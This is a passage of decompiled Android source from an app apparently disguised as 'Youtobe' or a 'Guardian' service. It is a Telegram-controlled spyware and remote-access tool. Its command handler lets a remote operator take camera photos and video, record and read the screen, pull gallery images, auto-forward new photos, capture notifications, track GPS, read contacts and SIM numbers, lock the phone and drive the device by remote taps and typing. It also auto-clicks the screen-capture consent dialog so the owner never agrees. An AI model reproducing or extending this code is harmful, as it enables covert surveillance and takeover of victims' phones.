    /* JADX INFO: Access modifiers changed from: private */
    public void updateNotifText(String str) {
        try {
            botState = str;
            if (this.notifMgr == null) {
                return;
            }
            String strShortStatus = shortStatus(str);
            if (strShortStatus.equals(lastNotifText)) {
                return;
            }
            lastNotifText = strShortStatus;
            this.notifMgr.notify(NOTIF_ID, buildNotif("🛡️ Guardian", strShortStatus));
        } catch (Exception unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void sendCrashLogIfAny() {
        File externalFilesDir;
        try {
            File file = new File("/storage/emulated/0/Download/cc_crash.txt");
            if (!file.exists()) {
                file = new File("/storage/emulated/0/cc_crash.txt");
            }
            if (!file.exists() && (externalFilesDir = getExternalFilesDir(null)) != null) {
                File file2 = new File(externalFilesDir, "cc_crash.txt");
                if (file2.exists()) {
                    file = file2;
                }
            }
            if (file.exists()) {
                StringBuilder sb = new StringBuilder();
                BufferedReader bufferedReader = new BufferedReader(new FileReader(file));
                while (true) {
                    String line = bufferedReader.readLine();
                    if (line == null || sb.length() >= 3500) {
                        break;
                    }
                    sb.append(line);
                    sb.append('\n');
                }
                bufferedReader.close();
                file.delete();
                if (sb.length() > 0) {
                    this.bot.sendMessage("💥 Crash log (ager crash):\n━━━━━━━━━━━━━\n" + ((Object) sb));
                }
            }
        } catch (Throwable unused) {
        }
    }

    private static String shortStatus(String str) {
        if (str == null) {
            return "⏳ Connecting…";
        }
        if (str.contains("Connected")) {
            return "🟢 Connected";
        }
        if (str.contains("retry") || str.contains("🔴") || str.contains("internet")) {
            return "🔴 Offline";
        }
        if (str.length() <= 28) {
            return str;
        }
        return str.substring(0, 28) + "…";
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX INFO: renamed from: handleRelayCommand, reason: merged with bridge method [inline-methods] */
    public void m12lambda$onStartCommand$0$comyoutobeappBotService(String str, String str2) {
        if (str != null) {
            try {
                if (str.trim().isEmpty()) {
                    return;
                }
                if (!"all".equals(str2)) {
                    Relay.speakFor(300000L);
                }
                if (str.startsWith("@voice|")) {
                    String[] strArrSplit = str.split("\\|", 4);
                    if (strArrSplit.length >= 2) {
                        String str3 = strArrSplit.length > 2 ? strArrSplit[2] : "audio/ogg";
                        long j = 0;
                        try {
                            if (strArrSplit.length > 3) {
                                j = Long.parseLong(strArrSplit[3]);
                            }
                        } catch (Throwable unused) {
                        }
                        m8lambda$handleUpdate$14$comyoutobeappBotService(strArrSplit[1], j, 0L, str3, false);
                        return;
                    }
                    return;
                }
                if (str.startsWith("@popup|")) {
                    String[] strArrSplit2 = str.split("\\|", 3);
                    if (strArrSplit2.length >= 3) {
                        PopupMessage.show(this, new String(Base64.decode(strArrSplit2[2], 2), "UTF-8"), Long.parseLong(strArrSplit2[1]) * 1000);
                        return;
                    }
                    return;
                }
                processCommand(str);
            } catch (Throwable th) {
                RecLog.d("relay command fail: " + th);
            }
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX INFO: renamed from: routeCommand, reason: merged with bridge method [inline-methods] */
    public void m9lambda$handleUpdate$8$comyoutobeappBotService(String str) {
        if (str != null) {
            try {
                if (str.trim().isEmpty()) {
                    return;
                }
                String lowerCase = str.toLowerCase(Locale.US);
                if (isLocalOnly(lowerCase)) {
                    processCommand(str);
                    return;
                }
                String strTarget = Relay.target();
                if (!"all".equals(strTarget)) {
                    if (strTarget.equals(Relay.myId())) {
                        processCommand(str);
                        return;
                    }
                    Iterator<Relay.Dev> it = Relay.devices().iterator();
                    while (it.hasNext()) {
                        if (it.next().id.equals(strTarget)) {
                            Relay.publish(strTarget, str);
                            return;
                        }
                    }
                    this.bot.sendMessage("⚠️ Target phone offline: " + targetName(strTarget) + "\n📱 /devices diye onno phone select korun ba /all pathan");
                    return;
                }
                if (isBroadcastAction(lowerCase)) {
                    Relay.publish("all", str);
                }
                processCommand(str);
            } catch (Throwable th) {
                RecLog.d("routeCommand fail: " + th);
            }
        }
    }

    /* JADX WARN: Failed to restore switch over string. Please report as a decompilation issue */
    private boolean isLocalOnly(String str) {
        String str2 = str.trim().split("\\s+")[0];
        str2.hashCode();
        byte b = -1;
        switch (str2.hashCode()) {
            case -2142767428:
                if (str2.equals("/seturl")) {
                    b = 0;
                }
                break;
            case -2129481503:
                if (str2.equals("/status")) {
                    b = 1;
                }
                break;
            case -2028787062:
                if (str2.equals("/weburl")) {
                    b = 2;
                }
                break;
            case -2001445788:
                if (str2.equals("/setpass")) {
                    b = 3;
                }
                break;
            case -2001279970:
                if (str2.equals("/setuser")) {
                    b = 4;
                }
                break;
            case -1999591380:
                if (str2.equals("/listmenu")) {
                    b = 5;
                }
                break;
            case -1911174138:
                if (str2.equals("/settoken")) {
                    b = 6;
                }
                break;
            case -1285499511:
                if (str2.equals("/removedevice")) {
                    b = 7;
                }
                break;
            case -332545337:
                if (str2.equals("/restartbot")) {
                    b = 8;
                }
                break;
            case -172384536:
                if (str2.equals("/adddevice")) {
                    b = 9;
                }
                break;
            case 1496850:
                if (str2.equals("/all")) {
                    b = 10;
                }
                break;
            case 1516256:
                if (str2.equals("/url")) {
                    b = 11;
                }
                break;
            case 1516280:
                if (str2.equals("/use")) {
                    b = 12;
                }
                break;
            case 46604272:
                if (str2.equals("/help")) {
                    b = 13;
                }
                break;
            case 46727501:
                if (str2.equals("/list")) {
                    b = 14;
                }
                break;
            case 46753294:
                if (str2.equals("/menu")) {
                    b = 15;
                }
                break;
            case 343957512:
                if (str2.equals("/reconnect")) {
                    b = 16;
                }
                break;
            case 1230963354:
                if (str2.equals("/everyone")) {
                    b = 17;
                }
                break;
            case 1448552646:
                if (str2.equals("/lists")) {
                    b = 18;
                }
                break;
            case 1455327635:
                if (str2.equals("/start")) {
                    b = 19;
                }
                break;
            case 1531720552:
                if (str2.equals("/webhook")) {
                    b = 20;
                }
                break;
            case 1722810181:
                if (str2.equals("/device")) {
                    b = 21;
                }
                break;
            case 1769038122:
                if (str2.equals("/botstatus")) {
                    b = 22;
                }
                break;
            case 1808650056:
                if (str2.equals("/geturl")) {
                    b = 23;
                }
                break;
            case 1867508174:
                if (str2.equals("/devices")) {
                    b = 24;
                }
                break;
        }
        switch (b) {
            default:
                if (!str.contains("📱 devices") && !str.contains("connected device")) {
                    return false;
                }
            case 0:
            case 1:
            case 2:
            case 3:
            case 4:
            case 5:
            case 6:
            case 7:
            case 8:
            case 9:
            case NOTIF_ID /* 10 */:
            case 11:
            case 12:
            case 13:
            case 14:
            case 15:
            case 16:
            case 17:
            case 18:
            case 19:
            case 20:
            case 21:
            case 22:
            case 23:
            case 24:
                return true;
        }
    }

    /* JADX WARN: Failed to restore switch over string. Please report as a decompilation issue */
    private boolean isBroadcastAction(String str) {
        String str2 = str.trim().split("\\s+")[0];
        str2.hashCode();
        byte b = -1;
        switch (str2.hashCode()) {
            case -2144680004:
                if (str2.equals("/scroll")) {
                    b = 0;
                }
                break;
            case -2077405919:
                if (str2.equals("/unmute")) {
                    b = 1;
                }
                break;
            case -2070439440:
                if (str2.equals("/devicelock")) {
                    b = 2;
                }
                break;
            case -1674485686:
                if (str2.equals("/phonelock")) {
                    b = 3;
                }
                break;
            case -1664301851:
                if (str2.equals("/voicestop")) {
                    b = 4;
                }
                break;
            case -1603307729:
                if (str2.equals("/soundoff")) {
                    b = 5;
                }
                break;
            case -1560821804:
                if (str2.equals("/lockphone")) {
                    b = 6;
                }
                break;
            case -1371248345:
                if (str2.equals("/mobilehardlock")) {
                    b = 7;
                }
                break;
            case -1261435041:
                if (str2.equals("/popupstop")) {
                    b = 8;
                }
                break;
            case -1059484986:
                if (str2.equals("/lockscreen")) {
                    b = 9;
                }
                break;
            case -998262977:
                if (str2.equals("/hardphonelock")) {
                    b = 10;
                }
                break;
            case -884599095:
                if (str2.equals("/hardlockphone")) {
                    b = 11;
                }
                break;
            case -677826373:
                if (str2.equals("/mobiledata")) {
                    b = 12;
                }
                break;
            case -603365597:
                if (str2.equals("/closepopup")) {
                    b = 13;
                }
                break;
            case 1502747:
                if (str2.equals("/gps")) {
                    b = 14;
                }
                break;
            case 1506256:
                if (str2.equals("/key")) {
                    b = 15;
                }
                break;
            case 1514772:
                if (str2.equals("/tap")) {
                    b = 16;
                }
                break;
            case 46732762:
                if (str2.equals("/lock")) {
                    b = 17;
                }
                break;
            case 46768840:
                if (str2.equals("/mute")) {
                    b = 18;
                }
                break;
            case 46906079:
                if (str2.equals("/ring")) {
                    b = 19;
                }
                break;
            case 46981097:
                if (str2.equals("/type")) {
                    b = 20;
                }
                break;
            case 271974529:
                if (str2.equals("/airplane")) {
                    b = 21;
                }
                break;
            case 583806878:
                if (str2.equals("/unlockhard")) {
                    b = 22;
                }
                break;
            case 759018080:
                if (str2.equals("/vibrate")) {
                    b = 23;
                }
                break;
            case 925738267:
                if (str2.equals("/unlockphone")) {
                    b = 24;
                }
                break;
            case 1005014817:
                if (str2.equals("/stopvoice")) {
                    b = 25;
                }
                break;
            case 1026196445:
                if (str2.equals("/screenstop")) {
                    b = 26;
                }
                break;
            case 1065580997:
                if (str2.equals("/hardlock")) {
                    b = 27;
                }
                break;
            case 1443083553:
                if (str2.equals("/flash")) {
                    b = 28;
                }
                break;
            case 1444143418:
                if (str2.equals("/gpson")) {
                    b = 29;
                }
                break;
            case 1452422621:
                if (str2.equals("/popup")) {
                    b = 30;
                }
                break;
            case 1455197760:
                if (str2.equals("/sound")) {
                    b = 31;
                }
                break;
            case 1455424619:
                if (str2.equals("/swipe")) {
                    b = 32;
                }
                break;
            case 1456102232:
                if (str2.equals("/toast")) {
                    b = 33;
                }
                break;
            case 1458969872:
                if (str2.equals("/write")) {
                    b = 34;
                }
                break;
            case 1514738224:
                if (str2.equals("/ringoff")) {
                    b = 35;
                }
                break;
            case 1621872242:
                if (str2.equals("/popupoff")) {
                    b = 36;
                }
                break;
            case 1689005731:
                if (str2.equals("/phoneunlock")) {
                    b = 37;
                }
                break;
            case 1818772852:
                if (str2.equals("/gpsoff")) {
                    b = 38;
                }
                break;
            case 2078135646:
                if (str2.equals("/hardunlock")) {
                    b = 39;
                }
                break;
        }
        switch (b) {
            default:
                if (!str.contains("🔦") && !str.contains("phone lock") && !str.contains("hard lock") && !str.contains("sound off") && !str.contains("vibrate")) {
                    return false;
                }
            case 0:
            case 1:
            case 2:
            case 3:
            case 4:
            case 5:
            case 6:
            case 7:
            case 8:
            case 9:
            case NOTIF_ID /* 10 */:
            case 11:
            case 12:
            case 13:
            case 14:
            case 15:
            case 16:
            case 17:
            case 18:
            case 19:
            case 20:
            case 21:
            case 22:
            case 23:
            case 24:
            case 25:
            case 26:
            case 27:
            case 28:
            case 29:
            case 30:
            case 31:
            case 32:
            case 33:
            case 34:
            case 35:
            case 36:
            case 37:
            case 38:
            case 39:
                return true;
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX INFO: renamed from: handleUpdate, reason: merged with bridge method [inline-methods] */
    public void m15lambda$pollLoop$4$comyoutobeappBotService(JSONObject jSONObject) {
        String strValueOf;
        try {
            JSONObject jSONObjectOptJSONObject = jSONObject.optJSONObject("callback_query");
            String strValueOf2 = null;
            if (jSONObjectOptJSONObject != null) {
                JSONObject jSONObjectOptJSONObject2 = jSONObjectOptJSONObject.optJSONObject("from");
                strValueOf2 = jSONObjectOptJSONObject2 != null ? String.valueOf(jSONObjectOptJSONObject2.optLong("id", -1L)) : null;
                if (strValueOf2 != null && strValueOf2.equals(this.bot.allowedUser())) {
                    this.bot.answerCallbackQuery(jSONObjectOptJSONObject.optString("id", ""));
                    final String strOptString = jSONObjectOptJSONObject.optString("data", "");
                    if (strOptString.startsWith("cmd:")) {
                        final String strSubstring = strOptString.substring(4);
                        EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.30
                            @Override // java.lang.Runnable
                            public final void run() {
                                BotService.this.m9lambda$handleUpdate$8$comyoutobeappBotService(strSubstring);
                            }
                        });
                        return;
                    }
                    if (strOptString.startsWith("use:")) {
                        final String strSubstring2 = strOptString.substring(4);
                        EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.31
                            @Override // java.lang.Runnable
                            public final void run() {
                                BotService.this.m10lambda$handleUpdate$9$comyoutobeappBotService(strSubstring2);
                            }
                        });
                        return;
                    }
                    if (strOptString.startsWith("cat:")) {
                        final String strSubstring3 = strOptString.substring(4);
                        EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.32
                            @Override // java.lang.Runnable
                            public final void run() {
                                BotService.this.m4lambda$handleUpdate$10$comyoutobeappBotService(strSubstring3);
                            }
                        });
                        return;
                    } else if (strOptString.startsWith("dev:")) {
                        final String strSubstring4 = strOptString.substring(4);
                        EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.33
                            @Override // java.lang.Runnable
                            public final void run() {
                                BotService.this.m5lambda$handleUpdate$11$comyoutobeappBotService(strSubstring4);
                            }
                        });
                        return;
                    } else {
                        if (strOptString.startsWith("popup:")) {
                            EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.34
                                @Override // java.lang.Runnable
                                public final void run() {
                                    BotService.this.m6lambda$handleUpdate$12$comyoutobeappBotService(strOptString);
                                }
                            });
                            return;
                        }
                        return;
                    }
                }
                return;
            }
            JSONObject jSONObjectOptJSONObject3 = jSONObject.optJSONObject("message");
            if (jSONObjectOptJSONObject3 != null) {
                JSONObject jSONObjectOptJSONObject4 = jSONObjectOptJSONObject3.optJSONObject("from");
                strValueOf = jSONObjectOptJSONObject4 != null ? String.valueOf(jSONObjectOptJSONObject4.optLong("id", -1L)) : null;
                String strOptString2 = jSONObjectOptJSONObject3.optString("text", null);
                JSONObject jSONObjectOptJSONObject5 = jSONObjectOptJSONObject3.optJSONObject("document");
                if (jSONObjectOptJSONObject5 != null && this.bot.allowedUser().equals(strValueOf)) {
                    final String strOptString3 = jSONObjectOptJSONObject5.optString("file_id", "");
                    final String strOptString4 = jSONObjectOptJSONObject5.optString("file_name", "file_" + System.currentTimeMillis());
                    final long jOptLong = jSONObjectOptJSONObject5.optLong("file_size", 0L);
                    EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.35
                        @Override // java.lang.Runnable
                        public final void run() {
                            BotService.this.m7lambda$handleUpdate$13$comyoutobeappBotService(strOptString3, strOptString4, jOptLong);
                        }
                    });
                    return;
                }
                JSONObject jSONObjectOptJSONObject6 = jSONObjectOptJSONObject3.optJSONObject("voice");
                if (jSONObjectOptJSONObject6 == null) {
                    jSONObjectOptJSONObject6 = jSONObjectOptJSONObject3.optJSONObject("audio");
                }
                if (jSONObjectOptJSONObject6 == null) {
                    jSONObjectOptJSONObject6 = jSONObjectOptJSONObject3.optJSONObject("video_note");
                }
                if (jSONObjectOptJSONObject6 != null && this.bot.allowedUser().equals(strValueOf)) {
                    final String strOptString5 = jSONObjectOptJSONObject6.optString("file_id", "");
                    final long jOptLong2 = jSONObjectOptJSONObject6.optLong("duration", 0L);
                    final long jOptLong3 = jSONObjectOptJSONObject6.optLong("file_size", 0L);
                    final String strOptString6 = jSONObjectOptJSONObject6.optString("mime_type", "audio/ogg");
                    final boolean z = jSONObjectOptJSONObject3.optJSONObject("video_note") != null;
                    String strTarget = Relay.target();
                    Relay.publish(strTarget, "@voice|" + strOptString5 + "|" + strOptString6 + "|" + jOptLong2);
                    if (!"all".equals(strTarget) && !Relay.myId().equals(strTarget)) {
                        this.bot.sendMessage("🔊 Voice pathano holo → " + targetName(strTarget));
                        return;
                    }
                    EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.36
                        @Override // java.lang.Runnable
                        public final void run() {
                            BotService.this.m8lambda$handleUpdate$14$comyoutobeappBotService(strOptString5, jOptLong2, jOptLong3, strOptString6, z);
                        }
                    });
                    return;
                }
                strValueOf2 = strOptString2;
            } else {
                strValueOf = null;
            }
            if (strValueOf2 != null && !strValueOf2.trim().isEmpty() && strValueOf != null) {
                if (strValueOf.equals(this.bot.allowedUser())) {
                    m9lambda$handleUpdate$8$comyoutobeappBotService(strValueOf2.trim());
                    return;
                }
                Log.w("CCV2-Guardian", "Unauthorized command attempt from user id (hash): " + (Long.parseLong(strValueOf) * 7919));
            }
        } catch (Exception e) {
            try {
                this.bot.sendMessage("⚠️ Parse error: " + e);
            } catch (Exception unused) {
            }
        }
    }

    /* JADX INFO: renamed from: lambda$handleUpdate$9$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m10lambda$handleUpdate$9$comyoutobeappBotService(String str) {
        Relay.setTarget(str);
        TelegramBot telegramBot = this.bot;
        StringBuilder sb = new StringBuilder("🎯 Target: ");
        sb.append("all".equals(str) ? "🌐 ALL devices" : targetName(str));
        telegramBot.sendMessage(sb.toString());
        sendDevices();
    }

    /* JADX WARN: Code duplicated, block: B:856:0x1079  */
    private void processCommand(final String str) {
        String string;
        String str2;
        boolean z;
        boolean z2;
        boolean z3;
        String str3;
        String str4;
        boolean z4;
        boolean z5;
        char c;
        String[] strArrSplit;
        long popupDur;
        String str5;
        int i;
        String str6;
        String str7;
        try {
            String lowerCase = str.toLowerCase(Locale.US);
            if (!lowerCase.equals("/start") && !lowerCase.equals("/help") && !str.startsWith("▶️")) {
                if (!lowerCase.equals("/control") && !lowerCase.equals("/remote") && !str.contains("Remote Control") && !str.contains("🎮 Remote")) {
                    if (lowerCase.startsWith("/tap ")) {
                        String[] strArrSplit2 = str.substring(5).trim().split("\\s+");
                        if (strArrSplit2.length < 2) {
                            this.bot.sendMessage("❌ Format: /tap <x> <y>");
                            return;
                        }
                        try {
                            int i2 = Integer.parseInt(strArrSplit2[0]);
                            int i3 = Integer.parseInt(strArrSplit2[1]);
                            boolean zTapAt = MyAccessibilityService.tapAt(i2, i3);
                            TelegramBot telegramBot = this.bot;
                            if (zTapAt) {
                                str7 = "👆 Tap ✅ (" + i2 + ", " + i3 + ")";
                            } else {
                                str7 = "❌ Tap fail — Accessibility ON ache kina dekhen";
                            }
                            telegramBot.sendMessage(str7);
                            return;
                        } catch (Exception unused) {
                            this.bot.sendMessage("❌ Format: /tap <x> <y>");
                            return;
                        }
                    }
                    if (lowerCase.startsWith("/swipe ")) {
                        String[] strArrSplit3 = str.substring(7).trim().split("\\s+");
                        if (strArrSplit3.length < 4) {
                            this.bot.sendMessage("❌ Format: /swipe <x1> <y1> <x2> <y2> [ms]");
                            return;
                        }
                        try {
                            this.bot.sendMessage(MyAccessibilityService.swipe(Integer.parseInt(strArrSplit3[0]), Integer.parseInt(strArrSplit3[1]), Integer.parseInt(strArrSplit3[2]), Integer.parseInt(strArrSplit3[3]), strArrSplit3.length >= 5 ? Integer.parseInt(strArrSplit3[4]) : 300) ? "👉 Swipe ✅" : "❌ Swipe fail — Accessibility ON?");
                            return;
                        } catch (Exception unused2) {
                            this.bot.sendMessage("❌ Format: /swipe <x1> <y1> <x2> <y2> [ms]");
                            return;
                        }
                    }
                    String strTrim = "";
                    if (!lowerCase.equals("/scroll") && !lowerCase.startsWith("/scroll ")) {
                        if (!lowerCase.startsWith("/type ") && !lowerCase.startsWith("/write ")) {
                            if (lowerCase.startsWith("/key ")) {
                                String strTrim2 = lowerCase.substring(5).trim();
                                boolean zGlobalAction = MyAccessibilityService.globalAction(strTrim2);
                                TelegramBot telegramBot2 = this.bot;
                                if (zGlobalAction) {
                                    str6 = "🎮 Key: " + strTrim2 + " ✅";
                                } else {
                                    str6 = "❌ Key fail — /key back | home | recents | notifications | quicksettings";
                                }
                                telegramBot2.sendMessage(str6);
                                return;
                            }
                            boolean zEquals = lowerCase.equals("/listen");
                            int i4 = NOTIF_ID;
                            if (!zEquals && !lowerCase.startsWith("/listen ") && !str.contains("🎙 Listen")) {
                                if (!lowerCase.equals("/use") && !lowerCase.startsWith("/use ")) {
                                    if (!lowerCase.equals("/all") && !lowerCase.equals("/everyone") && !str.contains("🌐 All devices")) {
                                        if (!lowerCase.equals("/connected-device") && !lowerCase.equals("/connected_device") && !lowerCase.equals("/devices") && !lowerCase.equals("/device") && !str.contains("Connected Device") && !str.contains("📱 Devices")) {
                                            if (!lowerCase.equals("/url") && !lowerCase.equals("/weburl") && !lowerCase.equals("/geturl") && !str.contains("🌐 URL") && !str.contains("Web URL")) {
                                                if (!lowerCase.startsWith("/seturl") && !lowerCase.startsWith("/webhook")) {
                                                    if (lowerCase.startsWith("/settoken")) {
                                                        String strTrim3 = str.replaceFirst("(?i)^/settoken", "").trim();
                                                        if (!strTrim3.isEmpty() && strTrim3.contains(":")) {
                                                            String strMaskToken = Config.maskToken(Config.token());
                                                            Config.setActiveCredentials(strTrim3, Config.user());
                                                            this.bot.sendMessage("✅ Bot token change kora holo (" + strMaskToken + " → " + Config.maskToken(strTrim3) + ")\n♻️ Notun token diye reconnect hocche...");
                                                            reloadBot();
                                                            return;
                                                        }
                                                        this.bot.sendMessage("🔑 Format: /settoken <BOT_TOKEN>\nExample: /settoken 1234567:AAH...\nEkhon: " + Config.maskToken(Config.token()));
                                                        return;
                                                    }
                                                    if (lowerCase.startsWith("/setuser")) {
                                                        String strTrim4 = str.replaceFirst("(?i)^/setuser", "").trim();
                                                        if (!strTrim4.isEmpty() && strTrim4.matches("\\d{4,}")) {
                                                            Config.setActiveCredentials(Config.token(), strTrim4);
                                                            this.bot.sendMessage("✅ Owner user id change kora holo: " + strTrim4 + "\n♻️ Ei id theke command ashbe.");
                                                            reloadBot();
                                                            return;
                                                        }
                                                        this.bot.sendMessage("👤 Format: /setuser <telegram_user_id>\nEkhon: " + Config.user());
                                                        return;
                                                    }
                                                    if (!lowerCase.startsWith("/setpass") && !lowerCase.startsWith("/uninstallpass")) {
                                                        if (lowerCase.startsWith("/adddevice")) {
                                                            str.replaceFirst("(?i)^/adddevice", "").trim().split("\\s*\\|\\s*");
                                                            this.bot.sendMessage("⛔ /adddevice nei\nBot token / user id app er vitorei thake (auto).\nChange korte: /settoken <token> · /setuser <id>");
                                                            return;
                                                        }
                                                        if (lowerCase.startsWith("/removedevice")) {
                                                            String strTrim5 = str.replaceFirst("(?i)^/removedevice", "").trim();
                                                            if (strTrim5.isEmpty()) {
                                                                this.bot.sendMessage("📱 Format: /removedevice <device id>\n/devices theke id dekhen");
                                                                return;
                                                            }
                                                            String strActiveId = Config.activeId();
                                                            boolean zRemoveDevice = Config.removeDevice(strTrim5);
                                                            this.bot.sendMessage(zRemoveDevice ? "🗑️ Device remove kora holo" : "❌ Remove holo na (last device remove jay na)");
                                                            if (zRemoveDevice && strTrim5.equals(strActiveId)) {
                                                                reloadBot();
                                                                return;
                                                            }
                                                            return;
                                                        }
                                                        if (lowerCase.equals("/gps on") || lowerCase.equals("/gpson") || lowerCase.equals("/location on")) {
                                                            z = true;
                                                        } else {
                                                            if (!str.contains("GPS ON")) {
                                                                if (lowerCase.equals("/gps off") || lowerCase.equals("/gpsoff") || lowerCase.equals("/location off")) {
                                                                    z2 = false;
                                                                } else {
                                                                    if (!str.contains("GPS OFF")) {
                                                                        if (!lowerCase.startsWith("/block ") && !lowerCase.equals("/blocklist")) {
                                                                            if (lowerCase.startsWith("/unblock ")) {
                                                                                blockApp(str.substring(9).trim(), false);
                                                                                return;
                                                                            }
                                                                            if (!lowerCase.equals("/soundoff") && !lowerCase.equals("/sound off") && !lowerCase.equals("/mute") && !lowerCase.equals("/silent") && !str.contains("Mute") && !str.contains("Sound OFF") && !str.contains("🔇")) {
                                                                                if (lowerCase.equals("/sound") || lowerCase.equals("/sound on") || lowerCase.equals("/unmute") || lowerCase.equals("/loud")) {
                                                                                    z3 = true;
                                                                                } else {
                                                                                    if (!str.contains("🔊")) {
                                                                                        if (lowerCase.startsWith("/contact ")) {
                                                                                            this.bot.sendMessage(searchContacts(str.substring(9).trim()));
                                                                                            return;
                                                                                        }
                                                                                        if (lowerCase.equals("/ip")) {
                                                                                            this.bot.sendMessage("🌐 IP ber korchi...");
                                                                                            sendIp();
                                                                                            return;
                                                                                        }
                                                                                        if (!lowerCase.equals("/siminfo") && !lowerCase.equals("/sim") && !lowerCase.equals("/sims") && !lowerCase.equals("/simnumber") && !lowerCase.equals("/mobilenumber") && !str.contains("📶")) {
                                                                                            if (lowerCase.equals("/notoff") || str.contains("Notif OFF") || str.contains("Notification Off") || str.contains("🔕")) {
                                                                                                try {
                                                                                                    NotifyListener.turnOffCapture();
                                                                                                    this.bot.sendMessage("🔕 Notification capture OFF kore dilam ✅\n(on korte: /noton)");
                                                                                                    return;
                                                                                                } catch (Exception e) {
                                                                                                    this.bot.sendMessage("❌ Capture off: " + e.getMessage());
                                                                                                    return;
                                                                                                }
                                                                                            }
                                                                                            if (lowerCase.equals("/noton") || str.contains("Notif ON") || str.contains("Notification On")) {
                                                                                                try {
                                                                                                    NotificationListenerService.requestRebind(new ComponentName(this, (Class<?>) NotifyListener.class));
                                                                                                    this.bot.sendMessage("🔔 Notification capture ON korar cheshta cholche...\n(connect hole ekta message ashbe)");
                                                                                                    return;
                                                                                                } catch (Exception e2) {
                                                                                                    this.bot.sendMessage("❌ Capture on: " + e2.getMessage() + "\n(Settings > Notification access e 'Youtobe' on ache kina check koro)");
                                                                                                    return;
                                                                                                }
                                                                                            }
                                                                                            if (!lowerCase.equals("/notifs") && !str.contains("🔔 Notifications") && !str.contains("/notifications")) {
                                                                                                if (!lowerCase.equals("/info") && !str.contains("/info") && !str.contains("📊 Info")) {
                                                                                                    if (!lowerCase.equals("/status") && !lowerCase.equals("/botstatus")) {
                                                                                                        if (lowerCase.equals("/reconnect")) {
                                                                                                            z4 = true;
                                                                                                        } else {
                                                                                                            if (!lowerCase.equals("/restartbot")) {
                                                                                                                if (lowerCase.equals("/frontpic")) {
                                                                                                                    z5 = true;
                                                                                                                } else {
                                                                                                                    if (!lowerCase.equals("/frontphoto")) {
                                                                                                                        if (!lowerCase.equals("/backpic") && !lowerCase.equals("/backphoto")) {
                                                                                                                            if (!lowerCase.equals("/front-camera") && !lowerCase.equals("/front_camera") && !lowerCase.equals("/frontvideo") && !lowerCase.startsWith("/frontvideo") && !str.contains("/front") && !str.contains("🤳") && !lowerCase.equals("front") && !str.contains("Front")) {
                                                                                                                                if (!lowerCase.equals("/backcamera") && !lowerCase.equals("/backvideo") && !lowerCase.startsWith("/backvideo") && !str.contains("/back") && !str.contains("📷") && !lowerCase.equals("back") && !str.contains("Back")) {
                                                                                                                                    if (!lowerCase.equals("/screenshot") && !str.contains("/screenshot") && !str.contains("📸") && !lowerCase.equals("screenshot") && !str.contains("Screenshot")) {
                                                                                                                                        if (!lowerCase.equals("/readscreen") && !lowerCase.equals("/screenread") && !lowerCase.equals("/read") && !lowerCase.equals("/screentext") && !str.contains("📖 Read Screen")) {
                                                                                                                                            if (!lowerCase.equals("/gallery") && !lowerCase.equals("/photos") && !lowerCase.equals("/gallery5") && !lowerCase.startsWith("/gallery") && !lowerCase.startsWith("/photos") && !str.contains("🖼 Gallery") && !lowerCase.equals("gallery") && !str.contains("Gallery")) {
                                                                                                                                                if (lowerCase.startsWith("/autophoto")) {
                                                                                                                                                    String strTrim6 = lowerCase.replace("/autophoto", "").trim();
                                                                                                                                                    boolean z6 = (strTrim6.equals("off") || strTrim6.equals("0") || strTrim6.equals("stop")) ? false : true;
                                                                                                                                                    PhotoWatcher.setOn(this, z6);
                                                                                                                                                    this.bot.sendMessage(z6 ? "📸 AUTO photo forward ON ✅\nPhone er camera diye notun pic tulla hole sathe sathe ei chat e ashbe" : "📸 AUTO photo forward OFF ✅\n(Notun camera pic ar pathabe na)");
                                                                                                                                                    return;
                                                                                                                                                }
                                                                                                                                                if (!lowerCase.equals("/livestop") && !lowerCase.equals("/liveoff") && !lowerCase.equals("/stoplive") && !str.contains("Live Stop") && !str.contains("⏹ Live")) {
                                                                                                                                                    if (!lowerCase.equals("/live") && !lowerCase.equals("/liveview") && !lowerCase.equals("/watch") && !lowerCase.startsWith("/live ") && !lowerCase.startsWith("/liveview ") && !str.contains("Live View") && !str.contains("🔴 Live")) {
                                                                                                                                                        if (!lowerCase.equals("/screenstop") && !str.contains("Screen Stop")) {
                                                                                                                                                            if (lowerCase.equals("/screenauth")) {
                                                                                                                                                                if (ScreenRecordService.hasLiveSession()) {
                                                                                                                                                                    this.bot.sendMessage("✅ Screen capture already authorized — /screen5 dilei AUTO record hobe");
                                                                                                                                                                    return;
                                                                                                                                                                }
                                                                                                                                                                if (MyAccessibilityService.isRunning()) {
                                                                                                                                                                    MyAccessibilityService.armConsentAutoclick();
                                                                                                                                                                    this.bot.sendMessage("📱 Consent window ashche — accessibility nijei 'Start now' click korbe\n(apnar tap lagbe na)");
                                                                                                                                                                } else {
                                                                                                                                                                    this.bot.sendMessage("📱 Screen capture permission dialog ashche —\n'Start Now' tap korun (ekbar tap = sob command AUTO)");
                                                                                                                                                                }
                                                                                                                                                                MainActivity.pendingConsentDur = -1;
                                                                                                                                                                Intent intent = new Intent(this, (Class<?>) ConsentActivity.class);
                                                                                                                                                                intent.addFlags(268435456);
                                                                                                                                                                intent.putExtra("dur", 0);
                                                                                                                                                                intent.putExtra("auto", MyAccessibilityService.isRunning());
                                                                                                                                                                startActivity(intent);
                                                                                                                                                                return;
                                                                                                                                                            }
                                                                                                                                                            if (!lowerCase.equals("/screen5") && !str.contains("Screen 5s")) {
                                                                                                                                                                if (!lowerCase.equals("/screen30") && !str.contains("Screen 30s")) {
                                                                                                                                                                    if (!lowerCase.equals("/screen60") && !lowerCase.equals("/screen1m") && !str.contains("Screen 1m")) {
                                                                                                                                                                        if (!lowerCase.startsWith("/flash") && !str.contains("🔦") && !lowerCase.equals("flash") && !str.contains("Flash")) {
                                                                                                                                                                            if (!lowerCase.equals("/location") && !str.contains("/location") && !str.contains("📍") && !lowerCase.equals("location") && !str.contains("Location")) {
